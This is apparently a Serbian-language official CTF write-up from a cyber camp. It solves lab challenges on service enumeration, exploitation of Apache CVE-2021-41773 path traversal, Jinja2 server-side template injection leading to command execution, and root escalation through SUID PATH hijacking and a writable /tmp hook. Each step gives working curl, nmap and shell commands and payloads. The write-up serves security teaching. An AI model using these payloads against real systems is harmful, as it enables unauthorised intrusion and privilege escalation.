# Dan 2 — Ofanzivna bezbednost

**HUB201 Winter Cyber Camp · 14–18. decembar 2026 · Beograd**  
Napredni trek · zvanični writeup

Ofanzivne tehnike: od izviđanja i eksploatacije do eskalacije privilegija. Zadaci dana (R1–R3) i bonus (BN2*).

---

## R1 · Enumeracija
**100 poena** · Ofanzivna bezbednost

**Zadatak.** Dobijaš dve mašine u izolovanoj lab mreži, srv i decoy. Kao napadač ih najpre izvidi: koji servisi rade, u kojim verzijama i koja verzija ima javno poznatu ranjivost.

### Rešenje

korak po korak

- Skeniraj obe mašine i očitaj verzije servisa:

 nmap -sV srv ; nmap -sV decoy (nema sudo; nmap radi kao connect scan -sT) srv: Apache 2.4.49 (Debian) na :80 + SSH na :22; decoy: Apache 2.4.58 (zakrpljen).

- Verzija web servera vidi se i iz zaglavlja: `curl -I http://srv/` → Server: Apache/2.4.49.

- Apache 2.4.49 ima javno poznati path traversal / RCE: CVE-2021-41773. To je flag.

Zašto baš srv (a ne decoy)

- decoy postoji da enumeracija bude stvarna („koja je mašina ranjiva?”), a ne „jedina druga mašina”. Samo 2.4.49 je ranjiva; 2.4.58 je zakrpljena.

**Odgovor:** `CVE-2021-41773`

---

## R2 · Prvi pristup
**200 poena** · Ofanzivna bezbednost

**Zadatak.** Iz R1 znaš da mašina srv ima ranjivu verziju web servera. Sad je iskoristi da dođeš do prvog pristupa i pročitaš flag koji pripada web korisniku na srv.

### Rešenje

korak po korak

- Flag je u home-u web korisnika: /home/www/user_flag.

- Put 1 — path traversal (čitanje fajla), zahteva --path-as-is u curl-u (da ne „ispravi” ../):

 curl --path-as-is 'http://srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/home/www/user_flag'

 → ispiše WSK{b4bc4a1d4463}

- Put 2 — isti CVE kao RCE (POST na /bin/sh kroz alias), pa:

 ... cat /home/www/user_flag → isti flag.

Zašto radi

- 2.4.49 dozvoljava da `%2e` (kodovana tačka) u putanji kroz alias servera izađe iz korena sajta, pa se čitaju fajlovi van web root-a (a u nekim konfiguracijama i izvršavaju komande).

**Flag:** `WSK{b4bc4a1d4463}`

---

## R3 · Root
**300 poena** · Ofanzivna bezbednost

**Zadatak.** Na mašinu srv ulaziš kao običan web korisnik. Cilj je root: neko je na sistemu ostavio pogrešno podešen program koji radi sa root privilegijama.

### Rešenje

korak po korak

- Nađi SUID programe: find / -perm -4000 -type f 2>/dev/null → /usr/local/bin/syscheck (nije standardan).

- `grep -aoE '[[:print:]]{4,}' /usr/local/bin/syscheck` (na srv-u nema `strings`; ili prebaci fajl u terminal pa `strings`) pokazuje da poziva pomoćni program `ps` RELATIVNOM putanjom (bez /usr/bin/ps) i ne čisti PATH — a radi kao root (SUID). To je greška u konfiguraciji.

- Podmetni svoj `ps` u direktorijum na koji možeš da pišeš, stavi ga ispred u PATH, pa pokreni syscheck:


```bash
printf '#!/bin/sh\ncat /root/root_flag\n' > /tmp/ps
chmod +x /tmp/ps
PATH=/tmp:$PATH /usr/local/bin/syscheck
```


 → tvoj `ps` se izvrši kao root i ispiše WSK{3a3bb3c5b3e9} iz /root/root_flag.

Zašto radi

- SUID root + poziv programa relativnom putanjom = PATH hijack: proces kao root pokrene tvoj `ps` jer je prvi u PATH-u. (ATT&CK T1548.001 + T1574.007.)

**Flag:** `WSK{3a3bb3c5b3e9}`

---

## BN2B · Poslednji build — izviđanje (1/3)
**150 poena** · Crveni tim · težina: lako · ATT&CK: T1046, T1083, T1595.003

**Zadatak.** Studio „Mamut Igre” te je, dva dana pred izlazak igre *Dunavski Vukovi*, unajmio da rekonstruišeš kako je napadač spolja mogao da dođe do njihovog build servera i podmetne nepotpisanu „hotfix” zakrpu. Dobijaš terminal u njihovoj izolovanoj staging mreži. Javljaju se dve mašine: `build` (build/patch dashboard) i `asset` (CDN za fajlove igre).

### Rešenje

Lanac od tri izazova na naprednom treku, Dan 2 (Ofanzivna bezbednost). Jedan terminal, dve mašine:

`build` (ranjiv dashboard, `escalation: true`) i `asset` (decoy). Svi flagovi `WSK{...}`.

#### BN2B — Izviđanje (150)

```
nmap -sV build asset # build:80 "Mamut Build Dashboard", asset:80 običan CDN
curl http://build/robots.txt # Disallow: /admin, /backup/
curl http://build/backup/ # listing: beleska.txt, app.py.bak
curl http://build/backup/beleska.txt # -> WSK{...} (enum flag) + otkriva SSTI "preview" i /admin
```

#### BN2C — Prvi pristup (250), SSTI → RCE kao uid 1000

```

curl -c jar -d 'user=red&password=red' http://build/admin/login

curl -b jar --data-urlencode 'notes={{7*7}}' http://build/admin/notes/preview

curl -b jar --data-urlencode \
 "notes={{cycler.__init__.__globals__.os.popen('cat /home/build/user_flag').read()}}" \
 http://build/admin/notes/preview # -> WSK{...} (user_flag)
```

#### BN2D — Root (300), SUID mambuild + /tmp hook

```

id # uid=1000(build) — nije root
find / -perm -4000 -type f 2>/dev/null # /usr/local/bin/mambuild
strings /usr/local/bin/mambuild # pokreće /tmp/mamut/post_build.sh
mkdir -p /tmp/mamut
printf 'cat /root/root_flag\ncat /root/trag.txt\n' > /tmp/mamut/post_build.sh
mambuild # hook se izvrši kao root -> WSK{...} (root_flag) + trag
```

**Flag:** `WSK{48abb08ece510f45}`

---

## BN2C · Poslednji build — prvi pristup (2/3)
**250 poena** · Crveni tim · težina: srednje · ATT&CK: T1190, T1059.004

**Zadatak.** Iz procurele rezervne kopije koda (BN2B) vidiš da admin deo dešborda ima opciju „pregled release notes” koja **renderuje tvoj tekst kao Jinja2 šablon** — klasičan Server-Side Template Injection (SSTI). Prijavi se na `/admin` (privremeni nalog prima bilo koje kredencijale), otvori pregled napomena i ubaci šablon-payload koji izvrši komandu na `build`.

### Rešenje

bonus, srednje (250). Drugi deo lanca „Operacija: Poslednji build” (BN2B → BN2C → BN2D); isti terminal i meta `build` kao BN2B (`terminal_of: BN2B`). Ceo lanac je i u writeup-u BN2B.

**Flag (BN2C):** `WSK{75c5e53b4cc1}` — `/home/build/user_flag` (uid 1000).

#### Ulaz: SSTI → RCE

Admin „notes preview” na `build` renderuje unos kroz Jinja2 bez zaštite — **server-side template
injection**. Prijava prima bilo koje kredencijale (iz BN2B beleške). Test `{{7*7}}` → `49` potvrđuje SSTI; onda se preko `os.popen` izvrši komanda kao korisnik `build` (uid 1000):

```
B=http://build
curl -s -c jar -d 'user=red&password=red' "$B/admin/login" -o /dev/null

curl -s -b jar --data-urlencode 'notes={{7*7}}' "$B/admin/notes/preview" # -> 49

curl -s -b jar --data-urlencode \
 "notes={{cycler.__init__.__globals__.os.popen(\"cat /home/build/user_flag\").read()}}" \
 "$B/admin/notes/preview" # -> WSK{75c5e53b4cc1}
```

#### Kako se dolazi do odgovora

- Iz BN2B (beleska.txt u `/backup/`) se zna za „preview” i admin panel.

- `{{7*7}}` → `49` dokazuje da se šablon izvršava.

- `cycler.__init__.__globals__.os.popen(...)` je standardan SSTI put do `os` u Jinja2 → RCE kao uid 1000 → čitanje `user_flag`.

**Flag:** `WSK{75c5e53b4cc1}`

---

## BN2D · Poslednji build — root (3/3)
**300 poena** · Crveni tim · težina: teško · ATT&CK: T1548.001, T1574.010

**Zadatak.** Kao korisnik `build` (uid 1000) imaš izvršavanje komandi, ali ne i root. Studijski „build wrapper” **`mambuild`** je SUID root program koji, kad finalizuje build, pokreće *post-build hook* skriptu — a putanju te skripte možeš da kontrolišeš jer je u folderu u koji smeš da pišeš. Podmetni svoj hook, pokreni `mambuild` i pročitaj **root flag** iz `/root/root_flag`.

### Rešenje

bonus, teško (300). Treći deo lanca „Operacija: Poslednji build”; isti terminal i meta `build` kao BN2B/BN2C (`terminal_of: BN2B`). Polazi od RCE kao uid 1000 (BN2C).

**Flag (BN2D):** `WSK{9d2dc453d1fa}` — `/root/root_flag`.

#### Eskalacija: SUID + /tmp hook

Na `build` je SUID-root `/usr/local/bin/mambuild` koji, kao deo „build” procesa, izvršava `/tmp/mamut/post_build.sh` **kao root**. `/tmp` je upisiv, pa korisnik `build` podmetne svoj hook i pokrene `mambuild`. Sve ide kroz isti SSTI/RCE kanal iz BN2C:

```

rce() { curl -s -b jar --data-urlencode \
 "notes={{cycler.__init__.__globals__.os.popen(\"$1\").read()}}" http://build/admin/notes/preview; }
rce "mkdir -p /tmp/mamut; printf 'cat /root/root_flag\n' > /tmp/mamut/post_build.sh; mambuild"

```

#### Kako se dolazi do odgovora

- Potraga za SUID: `find / -perm -4000 -type f`. `mambuild` nije standardan.

- `grep -aoE '[[:print:]]{4,}' /usr/local/bin/mambuild` (na build mašini nema `strings`) otkriva da poziva `/tmp/mamut/post_build.sh`.

- Pošto je `/tmp` upisiv, podmetne se hook koji čita `/root/root_flag`; `mambuild` ga izvrši kao root. (Postoji i `/root/trag.txt` — trag priče, nije flag.)

**Flag:** `WSK{9d2dc453d1fa}`
